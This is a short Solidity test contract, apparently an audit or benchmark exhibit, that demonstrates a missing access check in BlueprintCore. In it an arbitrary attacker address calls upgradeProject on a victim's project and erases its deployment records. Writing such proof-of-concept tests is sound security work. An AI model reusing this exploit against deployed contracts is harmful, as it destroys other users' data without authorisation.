// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintCore.sol";

contract Exploit_234_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);

        // Victim creates a project with a private deployment request
        vm.prank(victim);
        blueprint.createProjectIDAndPrivateDeploymentRequest(
            projectId, "base64Proposal", workerAddress, "serverURL"
        );

        // Confirm deployment exists
        (, , bytes32[] memory idsBefore) = blueprint.getProjectInfo(projectId);
        assertGt(idsBefore.length, 0, "no deployment before attack");

        // Attacker (any EOA) calls upgradeProject - should be forbidden but isn't
        bytes memory data = abi.encodeWithSelector(BlueprintCore.upgradeProject.selector, projectId);
        bool ok = _bypass("anyoneUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Verify project data erased: deployment list now empty
        (, , bytes32[] memory idsAfter) = blueprint.getProjectInfo(projectId);
        assertEq(idsAfter.length, 0, "deployment not erased");
    }
}
